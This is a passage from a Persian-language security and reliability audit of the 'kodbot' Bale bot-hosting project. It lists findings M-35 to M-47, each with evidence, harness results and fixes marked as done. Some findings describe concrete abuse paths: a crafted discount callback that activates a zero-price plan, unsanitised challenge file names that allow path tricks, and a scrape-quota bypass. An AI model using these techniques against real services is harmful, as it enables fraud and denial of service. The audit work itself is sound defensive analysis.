- **توضیح مشکل:** ادمین با تأیید، ردیف را به 'processing' می‌برد و apply در ترد پس‌زمینه اجرا می‌شود. اگر پروسه وسط کار ری‌استارت شود (deploy جدید Railway)، ردیف برای همیشه 'processing' می‌ماند: _pending_update_for_bot آن را «در انتظار» حساب می‌کند و کاربر دیگر هرگز نمی‌تواند آپدیت بفرستد، و cancel_pending_updates_for_bot (هنگام حذف ربات) فقط status='pending' را لغو می‌کند، پس pending_dir آن روی Volume باقی می‌ماند.
  - _جنبهی تکمیلی (G3-05):_ تأیید، درخواست را به processing می‌برد و کار را به thread پس‌زمینه می‌سپارد. اگر _do_apply_update_request پیش از finish() استثنا بدهد (مثلاً OperationalError در get_bot_row، OSError در بخش‌های بیرون از try داخلی _apply_bot_update_locked مانند bot_dir.mkdir هنگام پر بودن دیسک، یا Path(None) اگر pending_dir نباشد) یا پروسه‌ی اصلی وسط اعمال (نصب کتابخانه تا ۱۲۰ ثانیه) ری‌استارت شود (redeploy روی Railway)، وضعیت processing می‌ماند. هیچ کدی processing را بازیابی نمی‌کند. _pending_update_for_bot وضعیت‌های pending و processing را «در انتظار» می‌داند، پس صاحب ربات (و مدیر) دیگر هرگز نمی‌تواند آپدیت ثبت کند؛ handle_admin_reject_update فقط pending را می‌پذیرد؛ pending_dir نشت می‌کند و پیام مدیر روی «⏳ در حال اعمال» باقی می‌ماند.
- **شرایط وقوع:** ری‌استارت/کرش سرور در حین اعمال آپدیت تأییدشده.
- **تأثیر احتمالی:** قفل دائمی قابلیت آپدیت برای آن ربات و نشت دیسک در PENDING_UPDATES_DIR.
- **دلیل قرار گرفتن در سطح متوسط:** حالت نادر با اثر محدود و قابل‌رفع دستی → عادی.
- **راهکار اصلاح:** در cancel_pending_updates_for_bot شرط به status IN ('pending','processing') گسترش یابد؛ و در شروع برنامه (app.main کنار cleanup_old_staging) ردیف‌های 'processing' به 'pending' برگردند تا ادمین دوباره تصمیم بگیرد (اعمال آپدیت idempotent است و بکاپ دارد).
- **شواهد:** updates.py L209 `WHERE type='deploy_update' AND status='pending'`؛ update.py L55 `status IN ('pending','processing')` و L285 تنظیم 'processing'؛ هیچ کدی در app.py ردیف‌های processing را بازیابی نمی‌کند (جست‌وجوی 'processing' در پروژه).
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-36 — هر استثنا در زمان‌بند هفتگی thread را برای همیشه متوقف می‌کند

- **دسته:** پایداری | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G7-14
- **فایل و محل دقیق:**
  - `kodbot/tasks/weekly.py` — weekly_scheduler (L11-L20)
- **توضیح مشکل:** حلقه هیچ try/except ندارد؛ یک خطای DB (locked)، خطای send یا خطای create_discount_code در handle_weekly_stats_send/announce_weekly_winners از thread daemon بیرون می‌زند و thread بی‌صدا (بدون لاگ در Thread پیش‌فرض جز stderr) می‌میرد.
- **شرایط وقوع:** هر استثنا در شنبه ۰۹:۰۰.
- **تأثیر احتمالی:** آمار هفتگی و جوایز برندگان تا ری‌استارت بعدی دیگر اجرا نمی‌شوند.
- **دلیل قرار گرفتن در سطح متوسط:** پایداری سرویس پس‌زمینه؛ محدود به یک قابلیت.
- **راهکار اصلاح:** بدنه‌ی هر اجرا در try/except با log.error(traceback) قرار گیرد و دو کار مستقل از هم اجرا شوند تا شکست یکی دیگری را متوقف نکند؛ ثبت آخرین اجرای موفق (admin_settings) برای جلوگیری از اجرای تکراری بعد از ری‌استارت در همان دقیقه.
- **شواهد:** Harness: datetime جعلی (شنبه 2026-11-28 09:00:10) و handle_weekly_stats_send که RuntimeError('database is locked') می‌دهد → weekly_scheduler() استثنا را بیرون داد (در thread واقعی یعنی مرگ thread).
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-37 — خروجی ZIP کامل ربات: پردازش سنگین هم‌روند در worker، بدون سقف حجم، کپی خام DB در حال نوشتن و بدون گزارش خطا

- **دسته:** عملکرد | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G3-09
- **فایل و محل دقیق:**
  - `kodbot/handlers/hosting/bots.py` — handle_bot_full_export (L105-L158)
- **توضیح مشکل:** کل پوشه‌ی ربات (کد تا ۱۰۰MB، فایل‌های DB که ربات تا سقف RLIMIT_FSIZE=200MB می‌تواند بسازد، و لاگ) داخل worker فشرده و با api('sendDocument') با timeout=30 ارسال می‌شود. BALE_UPLOAD_LIMIT_MB بررسی نمی‌شود و نتیجه‌ی api نادیده گرفته می‌شود، پس در صورت شکست کاربر فقط «⏳ در حال آماده‌سازی» دیده و پیامی نمی‌گیرد؛ استثنای حین zip (حذف فایل توسط ربات در حال اجرا، PermissionError) نیز بی‌پیام است. فایل‌های SQLite ربات در حال اجرا به‌صورت خام با zf.write کپی می‌شوند که ممکن است نسخه‌ی ناسازگار/خراب بدهد (برخلاف db_export_service که snapshot سازگار می‌گیرد). نام فایل موقت export_{bot_id}_{int(time.time())}.zip برای دو کلیک در یک ثانیه یکسان است و دو handler روی یک فایل می‌نویسند و یکی فایل دیگری را unlink می‌کند. کلیک‌های مکرر چند worker را مشغول و چند zip بزرگ هم‌زمان روی Volume می‌سازد.
- **شرایط وقوع:** کلیک «📦 خروجی کامل (ZIP)» روی ربات بزرگ یا کلیک مکرر (صاحب یا مدیر).
- **تأثیر احتمالی:** اشغال worker، CPU و دیسک؛ خروجی DB احتمالاً خراب؛ شکست بی‌صدا.
- **دلیل قرار گرفتن در سطح متوسط:** مدیریت منابع و خطا در شرایط مشخص با اثر محدود؛ متوسط.
- **راهکار اصلاح:** اجرای پس‌زمینه با _run_async و قفل per-bot (bot_op_lock بدون انتظار، در صورت اشغال پیام BUSY)؛ مسیر موقت یکتا با tempfile.mkdtemp در TMP_EXPORT_DIR؛ کپی DBها با _snapshot_or_copy (services/hosting/db_files)؛ بررسی حجم نهایی با BALE_UPLOAD_LIMIT_MB؛ ارسال با _send_document_big و گزارش موفقیت/شکست به کاربر.
- **شواهد:** bots.py L122 نام فایل بر اساس ثانیه؛ L125-L130 rglob و zf.write خام؛ L147-L151 api('sendDocument', ...) بدون بررسی نتیجه؛ bale/client.py L13-L16 timeout=30؛ config/settings.py L35 BALE_UPLOAD_LIMIT_MB؛ services/hosting/databases.py db_export_service از _snapshot_or_copy و سقف حجم استفاده می‌کند.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-38 — ارسال هم‌روند تک‌تک فایل‌های پروژه به هر مدیر داخل worker؛ اشغال thread pool و سیل پیام

- **دسته:** عملکرد | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G3-02
- **فایل و محل دقیق:**
  - `kodbot/handlers/hosting/deploy.py` — handle_deploy_submit (L183-L222)؛ مشابه در update.py handle_bot_update_submit (L188-L209)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/hosting/update.py`
- **توضیح مشکل:** در حالت فایل‌به‌فایل، برای هر مدیر فایل اصلی و هر فایل اضافی جداگانه با send_document (api با timeout=30) ارسال می‌شود؛ تا MAX_ZIP_FILES=500 فایل ضرب در تعداد مدیران، همه به‌صورت هم‌روند داخل همان worker از ThreadPoolExecutor(max_workers=16). در حالت zip نیز _send_document_big با timeout=180 برای هر مدیر پشت‌سرهم اجرا می‌شود. update.py برای همین منظور یک review.zip واحد می‌سازد ولی deploy.py نه. پاسخ «درخواست ثبت شد» به کاربر تا پایان همه‌ی ارسال‌ها به تأخیر می‌افتد.
- **شرایط وقوع:** ثبت پروژه‌ای با ده‌ها/صدها فایل در حالت فایل‌به‌فایل، یا چند ثبت هم‌زمان (به‌ویژه همراه با G3-01).
- **تأثیر احتمالی:** هر ثبت می‌تواند یک worker را دقیقه‌ها تا ساعت‌ها مشغول کند؛ چند ثبت هم‌زمان کل ۱۶ worker را می‌گیرد و ربات اصلی برای همه بی‌پاسخ می‌شود؛ صندوق مدیران با صدها سند پر می‌شود.
- **دلیل قرار گرفتن در سطح متوسط:** مدیریت نادرست منابع و عملیات غیرضروری با اثر DoS محدود و وابسته به شرایط؛ متوسط.
- **راهکار اصلاح:** مانند update.py یک zip بررسی واحد از فایل‌های پروژه بسازید و فقط همان را برای هر مدیر بفرستید؛ کل اعلان مدیران (پیام، ذخیره‌ی admin_msg_id، سند) را با _run_async به پس‌زمینه ببرید و ابتدا وضعیت کاربر را پاک و پاسخ دهید؛ برای update.py هم ارسال review_zip را به پس‌زمینه منتقل کنید.
- **شواهد:** deploy.py L214-L221: send_document(admin_id, file_path, ...) و for extra in extra_files: send_document(admin_id, extra, ...)؛ settings.py L32 MAX_ZIP_FILES=500؛ bale/client.py L13-L16 (timeout=30) و L58-L64؛ app.py L98 ThreadPoolExecutor(max_workers=16)؛ update.py L188-L209 ساخت review.zip و _send_document_big هم‌روند.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-39 — ارسال همگانی روی خطاهای دائمی هم ۳ بار retry می‌کند، retry_after/429 را نادیده می‌گیرد و در هر تلاش کوئری DB اضافه می‌زند

- **دسته:** عملکرد | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G8-13
- **فایل و محل دقیق:**
  - `kodbot/services/broadcast.py` — _broadcast_to_all_users (L62-L126)
- **توضیح مشکل:** هر شکست (مثلاً کاربری که ربات را بلاک کرده یا خطای Markdown که برای همه یکسان است) تا retries+1 بار تکرار می‌شود؛ backoff واقعی 0، 0.4، 0.8 ثانیه است (برخلاف کامنت L109). _send_one در هر تلاش get_user (یک اتصال DB جدید) و در صورت نبود upsert_user اجرا می‌کند. فراخوانی‌ها (communication.py, content.py, bots.py, bot_store.py) همزمان و داخل ترد آپدیت هستند.
- **شرایط وقوع:** ارسال همگانی به پایگاه کاربری بزرگ با درصد قابل توجهی کاربر غیرقابل‌دسترس، یا متن با Markdown نامعتبر.
- **تأثیر احتمالی:** تا ۴ برابر درخواست API، احتمال rate limit و شکست گسترده‌تر، اشغال طولانی یک ترد و تاخیر پاسخ به مدیر.
- **دلیل قرار گرفتن در سطح متوسط:** مشکل timeout/retry و مصرف غیرضروری منابع، بدون از دست رفتن داده.
- **راهکار اصلاح:** فقط روی خطاهای گذرا (استثنای شبکه، 429، 5xx) retry شود و parameters.retry_after رعایت شود؛ خطاهای 400/403 بدون retry شمرده شوند؛ شاخه‌ی get_user/upsert_user حذف شود؛ send_broadcast به همین پیاده‌سازی واحد تفویض شود.
- **شواهد:** کد L102-L110: for attempt in range(retries + 1): result = _send_one(uid) ... time.sleep(0.2 * (2 * attempt)) → 0, 0.4, 0.8 ثانیه؛ L66-L68: user = get_user(uid); if not user: upsert_user(uid, '', '').
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-40 — ترکیب ایموجی تا ۱۸ درخواست HEAD ترتیبی (تا ۷۲ ثانیه) + GET در ترد آپدیت، بدون محدودیت نرخ؛ قابل استفاده برای اشغال همه‌ی تردها

- **دسته:** عملکرد | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G8-12
- **فایل و محل دقیق:**
  - `kodbot/services/emoji.py` — _find_kitchen_url (L17-L40) + handlers/fun.py handle_emoji_mix_input (L63-L148), handle_emoji_to_gif_input (L186-L247)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/fun.py`
- **توضیح مشکل:** برای هر جفت ایموجی ناموجود، ۹ تاریخ × ۲ ترتیب = ۱۸ HEAD با timeout=4 به‌صورت ترتیبی ارسال می‌شود و سپس GET با timeout=10. این کار داخل یکی از ۱۶ ترد پردازش آپدیت انجام می‌شود و state پس از ورودی نامعتبر باقی می‌ماند؛ هیچ cooldown یا فعال‌بودن کاربر بررسی نمی‌شود.
- **شرایط وقوع:** چند کاربر (یا یک کاربر با پیام‌های پیاپی) جفت ایموجی‌های بدون ترکیب یا در زمان کندی gstatic ارسال کنند.
- **تأثیر احتمالی:** اشغال تردهای ThreadPoolExecutor و کند/متوقف شدن پاسخ‌دهی کل ربات برای همه‌ی کاربران.
- **دلیل قرار گرفتن در سطح متوسط:** DoS جزئی با هزینه‌ی کم برای مهاجم؛ بدون نشت داده.
- **راهکار اصلاح:** کش LRU نتایج (c1,c2)→url/None، محدودیت نرخ ساده per-user (مثلاً یک درخواست در حال اجرا و cooldown چند ثانیه)، و سقف زمانی کل (deadline) برای حلقه یا کاهش تعداد تلاش‌ها؛ بدون افزودن وابستگی.
- **شواهد:** Harness با requests.head ماک‌شده (404): _find_kitchen_url('😀','🔥') → '' و 18 فراخوانی HEAD. app.py L98: ThreadPoolExecutor(max_workers=16).
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-41 — get_setting همه‌ی خطاهای DB را می‌بلعد و مقدار پیش‌فرض (از جمله توکن تستی پرداخت) برمی‌گرداند

- **دسته:** مدیریت خطا | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G7-12
- **فایل و محل دقیق:**
  - `kodbot/db/settings_store.py` — get_setting (L10-L16)
- **فایلهای مرتبط دیگر:** `kodbot/services/payments.py`
- **توضیح مشکل:** `except Exception: return default` باعث می‌شود خطای گذرا مثل «database is locked» (busy_timeout فعلی ۵ ثانیه، ۱۶ worker و threadهای پس‌زمینه) بی‌صدا به مقدار پیش‌فرض تبدیل شود: payment_token → توکن env/تستی، required_channels → کانال پیش‌فرض، about/help → متن پیش‌فرض. هیچ لاگی ثبت نمی‌شود.
- **شرایط وقوع:** قفل/خطای موقت SQLite هنگام خواندن تنظیم حساس (مثلاً هنگام send_invoice).
- **تأثیر احتمالی:** صدور فاکتور با توکن اشتباه/تستی، اعمال سیاست اشتباه بدون هیچ ردپایی؛ خطاهای واقعی schema پنهان می‌شوند.
- **دلیل قرار گرفتن در سطح متوسط:** مدیریت خطای ناقص با اثر امنیتی/مالی در شرایط خاص.
- **راهکار اصلاح:** فقط حالت «جدول وجود ندارد» (sqlite3.OperationalError no such table) به default تبدیل شود و بقیه‌ی خطاها با log.warning دوباره raise شوند؛ برای کلیدهای حساس (payment_token) فراخوان در صورت خطا عملیات را متوقف کند نه اینکه به default برود.
- **شواهد:** Harness: set_setting('payment_token','REAL-PROVIDER-TOKEN') سپس get_db را با تابعی که sqlite3.OperationalError('database is locked') می‌دهد جایگزین کردیم → get_setting('payment_token', settings.PAYMENT_TOKEN) مقداری با پیشوند 'WALLET-TEST-' برگرداند؛ در حالت عادی 'REAL-PROVIDER-TOKEN'.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-42 — درج متن کنترل‌شده توسط کاربر در پیام‌های Markdown بدون escape یا fallback؛ پیام‌ها (خوش‌آمد، اعلان تیکت به ادمین، پیام ادمین، پیام همگانی چالش) بی‌صدا ارسال نمی‌شوند

- **دسته:** مدیریت خطا | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G4_routes-14
- **فایل و محل دقیق:**
  - `kodbot/handlers/routes/community.py` — community.route_state ticket (L174-L196) و enterprise (L245-L330)؛ start.handle_start (L38، L43-L49)؛ admin.route_state admin_send_user_msg (L444-L448)، admin_reply_ticket (L519)، new_challenge_* (L586-L610)؛ libraries.set_mirror (L127)؛ web.web_project_name/web_group_name
- **فایلهای مرتبط دیگر:** `kodbot/bale/messaging.py`, `kodbot/handlers/routes/admin.py`, `kodbot/handlers/routes/libraries.py`, `kodbot/handlers/routes/web.py`, `kodbot/handlers/start.py`, `kodbot/services/broadcast.py`
- **توضیح مشکل:** send_message پیش‌فرض parse_mode='Markdown' دارد و در صورت خطای parse هیچ fallbackی ندارد (bale/client.py L24-L36). متن‌هایی مثل full_name کاربر، موضوع/متن تیکت، نام شرکت، متن پاسخ ادمین، عنوان چالش، نام پروژه/گروه داخل *...* یا `...` درج می‌شوند؛ کاراکترهای نامتوازن * _ ` [ باعث رد پیام توسط API و از دست رفتن بی‌صدای آن می‌شوند (خروجی api فقط برگردانده و نادیده گرفته می‌شود). پروژه خودش _send_md_safe را دقیقاً برای «اگر بله پارس نکرد» دارد ولی در این مسیرها استفاده نشده است.
- **شرایط وقوع:** کاربری با نام یا متن حاوی _ یا * نامتوازن (مثلاً ali_reza یا متن کد) تیکت بزند، /start کند یا ادمین چنین متنی بفرستد.
- **تأثیر احتمالی:** عدم اطلاع ادمین‌ها از تیکت/درخواست سازمانی، نرسیدن پیام خوش‌آمد و لینک دعوت به کاربر جدید، نرسیدن پاسخ ادمین، شکست پیام همگانی؛ بدون هیچ لاگ یا خطا.
- **دلیل قرار گرفتن در سطح متوسط:** مدیریت خطای ناقص در مسیرهای پرتکرار با اثر عملکردی و نه امنیتی؛ «متوسط».
- **راهکار اصلاح:** برای پیام‌های حاوی متن کاربر از bale/messaging._send_md_safe/_edit_md_safe استفاده شود یا متن کاربر با یک تابع escape مشترک (در bale/messaging) خنثی شود؛ پیام همگانی (services/broadcast) هم همین fallback را داشته باشد. نتیجه‌ی ok=false لاگ شود.
- **شواهد:** client.py L24-L36: send_message(..., parse_mode="Markdown") -> return api("sendMessage", d) بدون retry. messaging.py L20-L25: _send_md_safe: res = send_message(...); if not res.get("ok"): res = _send_plain(...). community.py L189-L195: send_message(admin_id, f"🎫 *تیکت جدید #{ticket_id}*\n\n👤 {user_name}\n📌 {subject}\n\n{text[:300]}", ...). start.py L38: send_message(user_id, f"👋 *{full_name} عزیز، خوش آمدید!*..."). admin.py L446: send_message(target_id, f"📩 *پیام از مدیر:*\n\n{text}"). رفتار دقیق API بله در خطای parse در این نوبت به‌صورت پویا آزموده نشد؛ وجود _send_md_safe در خود پروژه شاهد مشاهده‌ی این رفتار است.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-43 — خطاهای خواندن zip در extract_db_files_from_zip به DeployError تبدیل نمی‌شوند و کاربر بی‌پاسخ می‌ماند

- **دسته:** مدیریت خطا | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G2-07
- **فایل و محل دقیق:**
  - `kodbot/services/hosting/databases.py` — extract_db_files_from_zip (L300-L342، به‌ویژه L311 و L330-L338)
- **فایلهای مرتبط دیگر:** `kodbot/services/hosting/staging.py`
- **توضیح مشکل:** برخلاف extract_zip_safely (staging.py L219-L220) اینجا zipfile.ZipFile() و zf.open()/read داخل try نیستند؛ BadZipFile (CRC خراب، central directory ناقص)، NotImplementedError (روش فشرده‌سازی پشتیبانی‌نشده)، zlib.error، EOFError و OSError مستقیم به handle_bot_db_file می‌رسد که فقط DeployError را می‌گیرد. همچنین سقف تعداد ورودی و چک نسبت فشرده‌سازی (که در extract_zip_safely هست) اینجا وجود ندارد.
- **شرایط وقوع:** کاربر در جریان «آپلود/جایگزینی دیتابیس» یک zip خراب یا با روش فشرده‌سازی deflate64 بفرستد.
- **تأثیر احتمالی:** استثنا تا process_update بالا می‌رود و فقط لاگ می‌شود؛ کاربر هیچ پیامی نمی‌گیرد و در state bot_db_wait_file می‌ماند؛ traceback کامل در لاگ.
- **دلیل قرار گرفتن در سطح متوسط:** مدیریت خطای ناقص با اثر محدود روی تجربه‌ی کاربر → متوسط طبق تعریف.
- **راهکار اصلاح:** منطق پیمایش امن اعضای zip (اعتبارسنجی مسیر، رمز، symlink، سقف تعداد، شمارنده‌ی بایت و نسبت، و تبدیل خطاهای zipfile/zlib/OSError به DeployError) در یک helper مشترک در staging.py قرار گیرد و هر دو تابع از آن استفاده کنند.
- **شواهد:** اجرای پویا: zip با CRC دستکاری‌شده → extract_db_files_from_zip: `zipfile.BadZipFile: Bad CRC-32 for file 'data.db'` در حالی که extract_zip_safely: `DeployError(... (BadZipFile))`؛ zip با method=9 → extract_db_files_from_zip: `NotImplementedError: That compression method is not supported`؛ extract_zip_safely: DeployError. handlers/hosting/database.py L332-L336 فقط `except DeployError`.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-44 — callback enter_discount پلن/مدت را بدون اعتبارسنجی می‌پذیرد: دور زدن گارد قیمت checkout (خرید پلن free با مبلغ صفر) و گیرکردن state با KeyError

- **دسته:** اعتبارسنجی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G4_routes-10, G6-16
- **فایل و محل دقیق:**
  - `kodbot/handlers/routes/commerce.py` — route_callback شاخه enter_discount (L47-L50) و route_state enter_discount_code (L60-L92)
  - `kodbot/handlers/routes/commerce.py` — route_callback enter_discount: (L47-L50)، route_state enter_discount_code (L60-L92)؛ subscription.handle_pay_now (L124-L164)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/commerce/subscription.py`
- **توضیح مشکل:** plan و duration مستقیماً از callback_data در state ذخیره می‌شوند. در route_state با PLANS[plan]['subscriptions'][duration] خوانده می‌شوند: (الف) برای کلید ناموجود (مثلاً enterprise که subscriptions خالی دارد یا مقدار دلخواه) KeyError رخ می‌دهد، clear_state اجرا نمی‌شود و هر پیام متنی بعدی دوباره همان استثنا را می‌دهد؛ (ب) برای plan=free/monthly (قیمت 0) گارد handle_checkout (sub['price'] <= 0) دور زده می‌شود و با هر کد تخفیف معتبر state awaiting_payment با final_price=0 ساخته می‌شود؛ handle_pay_now سپس _activate_subscription را با amount=0 فرا می‌خواند که رکورد پرداخت paid با مبلغ صفر ثبت، کد تخفیف مصرف و gift_points (10) اضافه می‌کند.
  - _جنبهی تکمیلی (G6-16):_ enter_discount:<plan>:<duration> هر مقداری را در state می‌گذارد. route_state برای plan/duration ناموجود (مثلاً enterprise:monthly) با PLANS[plan]['subscriptions'][duration] KeyError می‌دهد و state enter_discount_code پاک نمی‌شود (هر پیام بعدی دوباره کرش). برای 'free:monthly' (قیمت 0) مسیر کامل می‌شود و handle_pay_now به‌خاطر final_price<=0 بدون درگاه، پلن free را فعال می‌کند: پلن پولی فعلی کاربر جایگزین می‌شود، کد تخفیف مصرف و ۱۰ امتیاز هدیه اضافه می‌شود. handle_checkout قیمت<=0 را رد می‌کند ولی handle_pay_now همین بررسی را تکرار نمی‌کند.
- **شرایط وقوع:** callback دست‌ساز enter_discount:free:monthly یا enter_discount:x:y از کاربری که کد تخفیف معتبر دارد/ندارد.
- **تأثیر احتمالی:** ثبت پرداخت‌های صفر جعلی در گزارش درآمد، کسب امتیاز به ازای مصرف کد، تغییر پلن کاربر به free با تاریخ انقضا؛ گیرکردن کاربر در state معیوب و لاگ استثنای تکراری.
- **دلیل قرار گرفتن در سطح متوسط:** نقض قاعده‌ی کسب‌وکار در مسیر پرداخت با اثر محدود؛ «متوسط».
- **راهکار اصلاح:** در شاخه‌ی enter_discount همان اعتبارسنجی handle_checkout اعمال شود (plan و duration موجود و price > 0)، و بهتر: plan/duration از state awaiting_payment فعلی (ساخته‌شده در checkout سمت سرور) خوانده شود نه از callback. در route_state هم PLANS.get/.get با پیام خطا و clear_state استفاده شود.
- **شواهد:** commerce.py L47-L49: parts = data.split(":"); set_state(user_id, "enter_discount_code", {"plan": parts[1], "duration": parts[2]}). L69-L72: plan_data = PLANS[plan]; sub = plan_data["subscriptions"][duration]; ... final_price = max(0, sub["price"] - amount_off). config/plans.py L34-L35: free.subscriptions.monthly price 0, gift_points 10؛ L120: enterprise subscriptions {}. subscription.handle_checkout: if not sub or sub["price"] <= 0: قیمت نامعتبر. handle_pay_now: if final_price <= 0: _activate_subscription(..., amount=0, ...). payments._activate_subscription L78-L80: gift_points اضافه می‌شود.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-45 — ارسال کد چالش: نام فایل کاربر بدون پاک‌سازی در مسیر، بدون سقف حجم/نوع، بدون بررسی وجود/مهلت چالش و بدون بازخورد در شکست

- **دسته:** اعتبارسنجی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G4_routes-12
- **فایل و محل دقیق:**
  - `kodbot/handlers/routes/community.py` — route_callback view_challenge/submit_challenge (L109-L125) و route_state submit_challenge (L197-L233)
- **توضیح مشکل:** (۱) file_name از message.document بدون پاک‌سازی در BOTS_DIR / f'challenge_{id}_{uid}_{file_name}' استفاده می‌شود؛ وجود '/' یا '..' باعث FileNotFoundError/مسیر ناخواسته می‌شود که گرفته نمی‌شود (فقط RequestException گرفته می‌شود) و state باقی می‌ماند؛ ارسال مجدد با همان نام فایل قبلی را بازنویسی می‌کند در حالی که رکورد DB جدید اضافه می‌شود. (۲) r.content کل فایل را بدون سقف در حافظه می‌خواند و هیچ بررسی پسوند/حجمی نیست؛ فایل دلخواه در پوشه‌ی ربات‌ها ذخیره و برای همه‌ی ادمین‌ها ارسال می‌شود. (۳) submit_challenge:<id> هر شناسه‌ای را می‌پذیرد؛ وجود چالش، وضعیت و deadline هیچ‌جا چک نمی‌شود (deadline فقط نمایش داده می‌شود). (۴) اگر getFile ناموفق باشد هیچ پیامی به کاربر داده نمی‌شود.
- **شرایط وقوع:** ارسال سند با نام حاوی '/'، فایل بزرگ یا غیرپایتونی، یا callback submit_challenge با شناسه‌ی ناموجود/منقضی.
- **تأثیر احتمالی:** استثنا و گیرکردن کاربر، مصرف حافظه/دیسک، ارسال فایل دلخواه به ادمین‌ها، پذیرش ارسال برای چالش ناموجود یا پس از مهلت، بازنویسی ارسال قبلی.
- **دلیل قرار گرفتن در سطح متوسط:** اعتبارسنجی ناقص ورودی فایل و حالت‌های لبه با اثر محدود (مسیر پیمایش عملاً به وجود پوشه‌ی پیشوندی نیاز دارد)؛ «متوسط».
- **راهکار اصلاح:** استفاده از services/hosting/staging.download_bale_file با سقف حجم مشخص؛ ساخت نام امن (Path(file_name).name + فیلتر کاراکتر، یا نام تولیدی مثل challenge_{id}_{uid}_{timestamp}.py) در یک زیرپوشه‌ی اختصاصی (مثلاً DATA_DIR/challenges) و بررسی _is_within؛ پذیرش فقط .py؛ بررسی وجود چالش و نگذشتن deadline در هر دو نقطه‌ی submit_challenge؛ پیام خطای عمومی و clear_state در همه‌ی شاخه‌های شکست. تغییر مسیر ذخیره برای فایل‌های جدید باید مستند شود (فایل‌های قدیمی دست نمی‌خورند).
- **شواهد:** community.py L122-L124: challenge_id = int(...); set_state(user_id, "submit_challenge", {"challenge_id": challenge_id}) بدون SELECT. L201: file_name = message["document"].get("file_name", "code.py"). L207: r = requests.get(download_url, timeout=30) (بدون stream). L209-L211: save_path = BOTS_DIR / f"challenge_{challenge_id}_{user_id}_{file_name}"; with open(save_path, "wb") ... داخل try که فقط requests.RequestException را می‌گیرد. L203: if file_info.get("ok"): ... بدون else. ripgrep 'deadline' در kodbot: فقط schema، نمایش در community.py L116 و درج در admin.py L596-L602.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-46 — دور زدن سهمیه‌ی روزانه‌ی استخراج: درخواست‌های pending/rejected شمرده نمی‌شوند

- **دسته:** اعتبارسنجی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G6-03
- **فایل و محل دقیق:**
  - `kodbot/services/web_scrape.py` — _today_scrape_count (L29-L36)؛ handlers/web/tools.py handle_web_scrape_url_input L123-L128 و L181-L211
- **فایلهای مرتبط دیگر:** `kodbot/handlers/web/tools.py`
- **توضیح مشکل:** شمارش سهمیه فقط ردیف‌های status='done' امروز را می‌شمارد. هر درخواست برای دامنه‌ای که هنوز verified نیست با status='pending' ثبت می‌شود و بعد از رد 'rejected' می‌شود؛ هیچ‌کدام در سهمیه حساب نمی‌شوند. پس کاربر رایگان (daily=1) می‌تواند تعداد نامحدود استخراج کامل انجام دهد و برای هر کدام فایل ZIP و پیام بازبینی برای همه‌ی مدیران ارسال می‌شود.
- **شرایط وقوع:** کاربر پشت سر هم URLهایی از دامنه‌های تأییدنشده (یا همان دامنه‌ی تأییدنشده) ارسال می‌کند.
- **تأثیر احتمالی:** سوءاستفاده‌ی نامحدود از قابلیت پرهزینه (تقویت G6-01/G6-02)، اسپم سند و پیام به همه‌ی مدیران، پر شدن دیسک با فایل‌های scrape_review_*.zip.
- **دلیل قرار گرفتن در سطح متوسط:** دور زدن محدودیت پلن و سوءاستفاده از قابلیت پرهزینه؛ متوسط (اثر DoS در G6-02 جداگانه بحرانی گزارش شده).
- **راهکار اصلاح:** سهمیه را بر اساس همه‌ی درخواست‌های امروز به‌جز آنهایی که به‌علت خطای سمت سرور شکست خورده‌اند بشمارید (status IN ('pending','done','rejected'))، یا یک ستون/جدول مصرف جدا؛ و حداکثر تعداد درخواست pending همزمان برای هر کاربر (مثلاً ۱). بررسی و درج باید atomic باشد (BEGIN IMMEDIATE) تا دو پیام همزمان هر دو عبور نکنند.
- **شواهد:** آزمایش harness: کاربر free (daily=1) 7 درخواست پشت سر هم ثبت کرد؛ `SELECT status,count(*)` → [('pending', 7)] و `_today_scrape_count(U)` → 0. کد: `... WHERE user_id=? AND created_at LIKE ? AND status='done'`.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-47 — همه‌ی کتابخانه‌های کاربران در site-packages مشترک خود میزبان نصب می‌شوند

- **دسته:** معماری | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G2-06
- **فایل و محل دقیق:**
  - `kodbot/services/hosting/requirements.py` — _pip_install_cmd (L89-L92)، auto_install (L197-L199)؛ همچنین services/libraries.py L21-L25 و handlers/admin/libraries.py L69
- **فایلهای مرتبط دیگر:** `kodbot/handlers/admin/libraries.py`, `kodbot/services/hosting/env_vars.py`, `kodbot/services/libraries.py`
